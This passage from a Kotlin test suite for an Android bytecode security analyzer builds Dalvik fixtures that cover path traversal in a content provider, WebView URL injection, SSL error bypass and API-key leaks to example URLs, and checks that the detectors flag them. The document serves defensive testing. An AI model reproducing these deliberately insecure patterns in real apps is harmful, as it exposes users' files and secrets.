                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 1, holderField),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                )
            )
        )

        val callerCls = ImmutableClassDef(
            "Lcom/test/KeyCaller;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/KeyCaller;", "send",
                    listOf(
                        ImmutableMethodParameter("Lcom/test/KeyHolder;", null, null),
                        ImmutableMethodParameter("Landroid/content/Context;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        11, // v0..v7 locals, v8=this, v9=holder, v10=ctx
                        listOf(
                            // 0..1: v0 = holder.getKey()
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 9, 0, 0, 0, 0, holderGet),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            // 2..8: HashMap v1: put("auth", v0); put("other", "clean")
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/util/HashMap;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, mapInit),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("auth")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 1, 2, 0, 0, 0, mapPut),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("other")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 4, ImmutableStringReference("clean")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 1, 3, 4, 0, 0, mapPut),
                            // 9..17: Builder 1 (live): url("https://live.example.com/data") + addHeader("X-Api-Key", map.get("auth"))
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 2, 0, 0, 0, mapGet),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 5),
                            ImmutableInstruction21c(Opcode.CHECK_CAST, 5, ImmutableTypeReference("Ljava/lang/String;")),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 6, ImmutableTypeReference("Lokhttp3/Request\$Builder;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 6, 0, 0, 0, 0, builderInit),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 7, ImmutableStringReference("https://live.example.com/data")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 6, 7, 0, 0, 0, builderUrl),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 7, ImmutableStringReference("X-Api-Key")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 6, 7, 5, 0, 0, builderAddHeader),
                            // 18..25: Builder 2 (clean slot): url("https://unrelated.example.com/ping") + addHeader("X-Other", map.get("other"))
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 3, 0, 0, 0, mapGet),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 5),
                            ImmutableInstruction21c(Opcode.CHECK_CAST, 5, ImmutableTypeReference("Ljava/lang/String;")),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 6, ImmutableTypeReference("Lokhttp3/Request\$Builder;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 6, 0, 0, 0, 0, builderInit),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 7, ImmutableStringReference("https://unrelated.example.com/ping")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 6, 7, 0, 0, 0, builderUrl),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 6, 3, 5, 0, 0, builderAddHeader),
                            // 26..33: Builder 3 (resource secret): ctx.getString(0x7f100099) -> url("https://res.example.com/secret")
                            ImmutableInstruction31i(Opcode.CONST, 4, 0x7f100099),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 10, 4, 0, 0, 0, ctxGetStr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 5),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 6, ImmutableTypeReference("Lokhttp3/Request\$Builder;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 6, 0, 0, 0, 0, builderInit),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 7, ImmutableStringReference("https://res.example.com/secret")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 6, 7, 0, 0, 0, builderUrl),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 6, 2, 5, 0, 0, builderAddHeader),
                            // 34..35: Dead branch must NOT associate https://dead.example.com/skip
                            ImmutableInstruction11n(Opcode.CONST_4, 4, 0),
                            // idx 35: if-eqz v4, +13u -> idx 41 (return-void)
                            ImmutableInstruction21t(Opcode.IF_EQZ, 4, 15),
                            // 36 (2u): new-instance v6, Builder
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 6, ImmutableTypeReference("Lokhttp3/Request\$Builder;")),
                            // 37 (3u): <init>
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 6, 0, 0, 0, 0, builderInit),
                            // 38 (2u): const-string v7, "https://dead.example.com/skip"
                            ImmutableInstruction21c(Opcode.CONST_STRING, 7, ImmutableStringReference("https://dead.example.com/skip")),
                            // 39 (3u): url
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 6, 7, 0, 0, 0, builderUrl),
                            // 40 (3u): addHeader with secret v0 -> total dead block = 2+3+2+3+3 = 13u, plus 2u for if-eqz = +15u!
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 6, 2, 0, 0, 0, builderAddHeader),
                            // 41: return-void
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classes = buildDexClasses(holderCls, callerCls)
        val eng = testEngine(
            classIndex = classes,
            resourceStringsById = mapOf(0x7f100099 to resSecret)
        )
        val flow = SensitiveStringFlowAnalyzer(eng).analyze(setOf(secret, resSecret))
        assertThat(flow[secret]).containsExactly("https://live.example.com/data")
        assertThat(flow[resSecret]).containsExactly("https://res.example.com/secret")
    }

    @Test
    fun `IntentExtraExtractor resolves multi-hop wrappers dynamic resource keys reflection and prunes dead branches`() {
        val getStrExtra = ImmutableMethodReference(
            "Landroid/content/Intent;", "getStringExtra", listOf("Ljava/lang/String;"), "Ljava/lang/String;"
        )
        val innerRead = ImmutableMethodReference(
            "Lcom/test/InnerWrap;", "read", listOf("Landroid/content/Intent;", "Ljava/lang/String;"), "Ljava/lang/String;"
        )
        val outerRead = ImmutableMethodReference(
            "Lcom/test/OuterWrap;", "read", listOf("Landroid/content/Intent;", "Ljava/lang/String;"), "Ljava/lang/String;"
        )
        val ctxGetStr = ImmutableMethodReference("Landroid/content/Context;", "getString", listOf("I"), "Ljava/lang/String;")
        val sbInit = ImmutableMethodReference("Ljava/lang/StringBuilder;", "<init>", listOf("Ljava/lang/String;"), "V")
        val sbAppend = ImmutableMethodReference("Ljava/lang/StringBuilder;", "append", listOf("Ljava/lang/String;"), "Ljava/lang/StringBuilder;")
        val sbToStr = ImmutableMethodReference("Ljava/lang/StringBuilder;", "toString", emptyList(), "Ljava/lang/String;")
        val getDeclMethod = ImmutableMethodReference(
            "Ljava/lang/Class;", "getDeclaredMethod",
            listOf("Ljava/lang/String;", "[Ljava/lang/Class;"), "Ljava/lang/reflect/Method;"
        )
        val mInvoke = ImmutableMethodReference(
            "Ljava/lang/reflect/Method;", "invoke",
            listOf("Ljava/lang/Object;", "[Ljava/lang/Object;"), "Ljava/lang/Object;"
        )

        val innerCls = ImmutableClassDef(
            "Lcom/test/InnerWrap;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/InnerWrap;", "read",
                    listOf(ImmutableMethodParameter("Landroid/content/Intent;", null, null), ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "Ljava/lang/String;", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        3, // v0 local, v1=intent, v2=key
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 2, 0, 0, 0, getStrExtra),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                )
            )
        )
        val outerCls = ImmutableClassDef(
            "Lcom/test/OuterWrap;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/OuterWrap;", "read",
                    listOf(ImmutableMethodParameter("Landroid/content/Intent;", null, null), ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "Ljava/lang/String;", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        3, // v0 local, v1=intent, v2=key
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 2, 0, 0, 0, innerRead),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                )
            )
        )
        val targetAct = ImmutableClassDef(
            "Lcom/test/TargetAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/TargetAct;", "handle",
                    listOf(ImmutableMethodParameter("Landroid/content/Intent;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        9, // v0..v6 locals, v7=this, v8=intent
                        listOf(
                            // 1. 2-hop wrapper read: OuterWrap.read(intent, "two_hop_key")
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("two_hop_key")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 8, 0, 0, 0, 0, outerRead),
                            // 2. Resource string key: intent.getStringExtra(this.getString(0x7f100010))
                            ImmutableInstruction31i(Opcode.CONST, 1, 0x7f100010),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 7, 1, 0, 0, 0, ctxGetStr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 8, 0, 0, 0, 0, getStrExtra),
                            // 3. StringBuilder dynamic key: "dyn_" + "extra"
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Ljava/lang/StringBuilder;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("dyn_")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 2, 0, 0, 0, 0, sbInit),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("extra")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 2, 0, 0, 0, 0, sbAppend),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, sbToStr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 8, 0, 0, 0, 0, getStrExtra),
                            // 4. Reflective Intent.putExtra("refl_key", "refl_val")
                            ImmutableInstruction21c(Opcode.CONST_CLASS, 3, ImmutableTypeReference("Landroid/content/Intent;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 4, ImmutableStringReference("putExtra")),
                            ImmutableInstruction11n(Opcode.CONST_4, 5, 2),
                            ImmutableInstruction22c(Opcode.NEW_ARRAY, 6, 5, ImmutableTypeReference("[Ljava/lang/Class;")),
                            ImmutableInstruction21c(Opcode.CONST_CLASS, 0, ImmutableTypeReference("Ljava/lang/String;")),
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 0),
                            ImmutableInstruction23x(Opcode.APUT_OBJECT, 0, 6, 1),
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 1),
                            ImmutableInstruction23x(Opcode.APUT_OBJECT, 0, 6, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 3, 4, 6, 0, 0, getDeclMethod),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
                            ImmutableInstruction22c(Opcode.NEW_ARRAY, 6, 5, ImmutableTypeReference("[Ljava/lang/Object;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("refl_key")),
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 0),
                            ImmutableInstruction23x(Opcode.APUT_OBJECT, 0, 6, 1),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("refl_val")),
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 1),
                            ImmutableInstruction23x(Opcode.APUT_OBJECT, 0, 6, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 3, 8, 6, 0, 0, mInvoke),
                            // 5. Dead branch: const/4 v1, 0; if-eqz v1, +7 -> return-void
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 0),
                            ImmutableInstruction21t(Opcode.IF_EQZ, 1, 7),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("dead_branch_key")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 8, 0, 0, 0, 0, getStrExtra),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classes = buildDexClasses(innerCls, outerCls, targetAct)
        val eng = testEngine(
            classIndex = classes,
            resourceStringsById = mapOf(0x7f100010 to "res_extra_key")
        )
        val extractor = IntentExtraExtractor(eng, setOf("Lcom/test/TargetAct;"))
        extractor.preScanForWrappers()
        val actCls = classes["Lcom/test/TargetAct;"]!!
        extractor.process(actCls, MethodContext.buildForClass(actCls, eng))

        val keys = extractor.getResults().map { it.extraKey }
        assertThat(keys).containsExactly("two_hop_key", "res_extra_key", "dyn_extra", "refl_key")
    }

    @Test
    fun `SecurityPatternDetector uses LocalHeapTaintEngine for HashMap flows aliased canonical kill and dead branch pruning`() {
        val getLastSeg = ImmutableMethodReference("Landroid/net/Uri;", "getLastPathSegment", emptyList(), "Ljava/lang/String;")
        val mapInit = ImmutableMethodReference("Ljava/util/HashMap;", "<init>", emptyList(), "V")
        val mapPut = ImmutableMethodReference("Ljava/util/HashMap;", "put", listOf("Ljava/lang/Object;", "Ljava/lang/Object;"), "Ljava/lang/Object;")
        val mapGet = ImmutableMethodReference("Ljava/util/HashMap;", "get", listOf("Ljava/lang/Object;"), "Ljava/lang/Object;")
        val fileInit = ImmutableMethodReference("Ljava/io/File;", "<init>", listOf("Ljava/io/File;", "Ljava/lang/String;"), "V")
        val getCanon = ImmutableMethodReference("Ljava/io/File;", "getCanonicalPath", emptyList(), "Ljava/lang/String;")
        val startsWith = ImmutableMethodReference("Ljava/lang/String;", "startsWith", listOf("Ljava/lang/String;"), "Z")
        val pfdOpen = ImmutableMethodReference("Landroid/os/ParcelFileDescriptor;", "open", listOf("Ljava/io/File;", "I"), "Landroid/os/ParcelFileDescriptor;")
        val getStrExtra = ImmutableMethodReference("Landroid/content/Intent;", "getStringExtra", listOf("Ljava/lang/String;"), "Ljava/lang/String;")
        val loadUrl = ImmutableMethodReference("Landroid/webkit/WebView;", "loadUrl", listOf("Ljava/lang/String;"), "V")
        val sslProceed = ImmutableMethodReference("Landroid/webkit/SslErrorHandler;", "proceed", emptyList(), "V")

        // 1. Vulnerable path traversal through HashMap key "p"
        val mapPathVuln = listOf(
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, getLastSeg),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Ljava/util/HashMap;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 3, 0, 0, 0, 0, mapInit),
            ImmutableInstruction21c(Opcode.CONST_STRING, 4, ImmutableStringReference("p")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 3, 4, 2, 0, 0, mapPut),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 3, 4, 0, 0, 0, mapGet),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 5),
            ImmutableInstruction21c(Opcode.CHECK_CAST, 5, ImmutableTypeReference("Ljava/lang/String;")),
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 6, ImmutableTypeReference("Ljava/io/File;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 6, 0, 5, 0, 0, fileInit),
            ImmutableInstruction11n(Opcode.CONST_4, 7, 0),
            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 6, 7, 0, 0, 0, pfdOpen),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        val dMapVuln = SecurityPatternDetector(testEngine())
        dMapVuln.processMethod("Lcom/test/Prov;", "openFile", mapPathVuln, isProvider = true)
        assertThat(dMapVuln.getResults().map { it.category }).containsExactly("PATH_TRAVERSAL_OPEN")

        // 2. Sanitized via aliased File register (v8 = v6; v8.getCanonicalPath().startsWith("/safe"); open(v6)) -> SAFE
        val aliasedCanonSafe = listOf(
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, getLastSeg),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 6, ImmutableTypeReference("Ljava/io/File;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 6, 0, 2, 0, 0, fileInit),
            ImmutableInstruction12x(Opcode.MOVE_OBJECT, 8, 6),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 8, 0, 0, 0, 0, getCanon),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 5),
            ImmutableInstruction21c(Opcode.CONST_STRING, 4, ImmutableStringReference("/safe")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 4, 0, 0, 0, startsWith),
            ImmutableInstruction11n(Opcode.CONST_4, 7, 0),
            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 6, 7, 0, 0, 0, pfdOpen),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        val dAliasCanon = SecurityPatternDetector(testEngine())
        dAliasCanon.processMethod("Lcom/test/Prov;", "openFile", aliasedCanonSafe, isProvider = true)
        assertThat(dAliasCanon.getResults()).isEmpty()

        // 3. WebView URL injection through HashMap -> WEBVIEW_URL_INJECTION; dead-branch SslErrorHandler.proceed() -> pruned
        val webAndDeadSsl = listOf(
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("u")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 2, 0, 0, 0, getStrExtra),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 4, ImmutableTypeReference("Ljava/util/HashMap;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 4, 0, 0, 0, 0, mapInit),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 4, 2, 3, 0, 0, mapPut),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 4, 2, 0, 0, 0, mapGet),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 5),
            ImmutableInstruction21c(Opcode.CHECK_CAST, 5, ImmutableTypeReference("Ljava/lang/String;")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 5, 0, 0, 0, loadUrl),
            // Dead branch around SslErrorHandler.proceed()
            ImmutableInstruction11n(Opcode.CONST_4, 6, 0),
            ImmutableInstruction21t(Opcode.IF_EQZ, 6, 5),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 7, 0, 0, 0, 0, sslProceed),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        val dWeb = SecurityPatternDetector(testEngine())
        dWeb.processMethod("Lcom/test/WebAct;", "onCreate", webAndDeadSsl, isProvider = false)
        assertThat(dWeb.getResults().map { it.category }).containsExactly("WEBVIEW_URL_INJECTION")
    }

    @Test
    fun `DynamicReceiverExtractor and ComponentAccessAnalyzer isolate two-way IF_EQ non-zero R8 merged receivers`() {
        val brInit = ImmutableMethodReference("Landroid/content/BroadcastReceiver;", "<init>", emptyList(), "V")
        val mergedInit = ImmutableMethodReference("Lcom/test/TwoWayRecv;", "<init>", listOf("I"), "V")
        val tagField = ImmutableFieldReference("Lcom/test/TwoWayRecv;", "tag", "I")
        val filterInit = ImmutableMethodReference("Landroid/content/IntentFilter;", "<init>", listOf("Ljava/lang/String;"), "V")
        val regRecv = ImmutableMethodReference(
            "Landroid/content/Context;", "registerReceiver",
            listOf("Landroid/content/BroadcastReceiver;", "Landroid/content/IntentFilter;", "I"),
            "Landroid/content/Intent;"
        )
        val getAction = ImmutableMethodReference("Landroid/content/Intent;", "getAction", emptyList(), "Ljava/lang/String;")
        val getStrExtra = ImmutableMethodReference("Landroid/content/Intent;", "getStringExtra", listOf("Ljava/lang/String;"), "Ljava/lang/String;")

        // onReceive checks `if (this.tag == 2)` -> reads extra; else (tag == 1) -> getAction only
        val mergedRecv = ImmutableClassDef(
            "Lcom/test/TwoWayRecv;", AccessFlags.PUBLIC.value, "Landroid/content/BroadcastReceiver;",
            null, null, null,
            listOf(ImmutableField("Lcom/test/TwoWayRecv;", "tag", "I", AccessFlags.PUBLIC.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/TwoWayRecv;", "<init>",
                    listOf(ImmutableMethodParameter("I", null, null)),
                    "V", AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(
                        2, // v0=this, v1=tag
                        listOf(
                            ImmutableInstruction22c(Opcode.IPUT, 1, 0, tagField),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, brInit),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/TwoWayRecv;", "onReceive",
                    listOf(
                        ImmutableMethodParameter("Landroid/content/Context;", null, null),
                        ImmutableMethodParameter("Landroid/content/Intent;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6, // v0..v2 locals, v3=this, v4=ctx, v5=intent
                        listOf(
                            // idx 0 (addr 0, 2u): iget v0, v3, tag:I
                            ImmutableInstruction22c(Opcode.IGET, 0, 3, tagField),
                            // idx 1 (addr 2, 1u): const/4 v1, 2
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 2),
                            // idx 2 (addr 3, 2u): if-eq v0, v1, +7 -> addr 10 (idx 6: case 2)
                            ImmutableInstruction22t(Opcode.IF_EQ, 0, 1, 7),
                            // idx 3..5 (addr 5..9): else (case 1) -> getAction only
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 5, 0, 0, 0, 0, getAction),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction10x(Opcode.RETURN_VOID),
                            // idx 6..9 (addr 10..16): case 2 -> getStringExtra("cmd")
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("cmd")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 2, 0, 0, 0, getStrExtra),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val host = ImmutableClassDef(
            "Lcom/test/TwoWayHost;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/TwoWayHost;", "registerBoth", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6, // v0..v4 locals, v5=this
                        listOf(
                            // Registration 1: tag = 1 (action-only)
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lcom/test/TwoWayRecv;")),
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, mergedInit),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Landroid/content/IntentFilter;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("com.test.ACT_ONE")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 2, 3, 0, 0, 0, filterInit),
                            ImmutableInstruction11n(Opcode.CONST_4, 4, 2),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 4, 5, 0, 2, 4, 0, regRecv),
                            // Registration 2: tag = 2 (payload-reading)
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lcom/test/TwoWayRecv;")),
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 2),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, mergedInit),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Landroid/content/IntentFilter;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("com.test.ACT_TWO")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 2, 3, 0, 0, 0, filterInit),
                            ImmutableInstruction11n(Opcode.CONST_4, 4, 2),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 4, 5, 0, 2, 4, 0, regRecv),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classes = buildDexClasses(mergedRecv, host)
        val eng = testEngine(classes)
        val dyn = DynamicReceiverExtractor(eng)
        dyn.process(classes["Lcom/test/TwoWayHost;"]!!, emptyMap())
        val recs = dyn.getResults()
        val r1 = recs.first { it.actions == listOf("com.test.ACT_ONE") }
        val r2 = recs.first { it.actions == listOf("com.test.ACT_TWO") }
        assertThat(r1.receiverClassId).isEqualTo(1)
        assertThat(r2.receiverClassId).isEqualTo(2)

        val manifest = ManifestAnalysis("com.test", emptyList(), emptyList(), emptyList(), emptyList(), emptyList(), targetSdkVersion = 34)
        val access = ComponentAccessAnalyzer(eng)
        assertThat(access.analyzeDynamicReceiver(r1, manifest)!!.readsIncomingPayload).isFalse()
        assertThat(access.analyzeDynamicReceiver(r2, manifest)!!.readsIncomingPayload).isTrue()
    }

    @Test
    fun `LocalHeapTaintEngine prunes mutually exclusive IEEE-754 correlated branches and tracks Apache HttpClient entity leaks`() {
        val mathRandom = ImmutableMethodReference("Ljava/lang/Math;", "random", emptyList(), "D")
        val getDeviceId = ImmutableMethodReference("Landroid/telephony/TelephonyManager;", "getDeviceId", emptyList(), "Ljava/lang/String;")
        val logI = ImmutableMethodReference("Landroid/util/Log;", "i", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")
        val strEntityInit = ImmutableMethodReference("Lorg/apache/http/entity/StringEntity;", "<init>", listOf("Ljava/lang/String;"), "V")
        val httpPostInit = ImmutableMethodReference("Lorg/apache/http/client/methods/HttpPost;", "<init>", listOf("Ljava/lang/String;"), "V")
        val setEntity = ImmutableMethodReference("Lorg/apache/http/client/methods/HttpPost;", "setEntity", listOf("Lorg/apache/http/HttpEntity;"), "V")
        val httpExec = ImmutableMethodReference(
            "Lorg/apache/http/client/HttpClient;", "execute",
            listOf("Lorg/apache/http/client/methods/HttpUriRequest;"), "Lorg/apache/http/HttpResponse;"
        )

        // 1. PathSensitivity (TN): if (c < 0) id = getDeviceId(); if (!(c < 0)) Log.i("t", id);
        // Code unit offsets:
        // [0] const-wide/16 v5, 0 (2u) -> addr 0
        // [1] const-string v2, "" (2u) -> addr 2
        // [2] invoke-static Math.random() (3u) -> addr 4
        // [3] move-result-wide v0 (1u) -> addr 7
        // [4] cmpg-double v4, v0, v5 (2u) -> addr 8
        // [5] if-gez v4, +6 (2u) -> addr 10, taken=addr 16 ([8])
        // [6] invoke-virtual tm.getDeviceId() (3u) -> addr 12
        // [7] move-result-object v2 (1u) -> addr 15
        // [8] cmpg-double v4, v0, v5 (2u) -> addr 16
        // [9] if-ltz v4, +7 (2u) -> addr 18, taken=addr 25 ([12])
        // [10] const-string v4, "TAG" (2u) -> addr 20
        // [11] invoke-static Log.i(v4, v2) (3u) -> addr 22
        // [12] return-void (1u) -> addr 25
        val pathSensitiveCls = ImmutableClassDef(
            "Lcom/test/PathSensitiveAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/PathSensitiveAct;", "checkCorrelated",
                    listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        9, // v0..v6 locals, v7=this, v8=tm
                        listOf(
                            ImmutableInstruction21s(Opcode.CONST_WIDE_16, 5, 0),
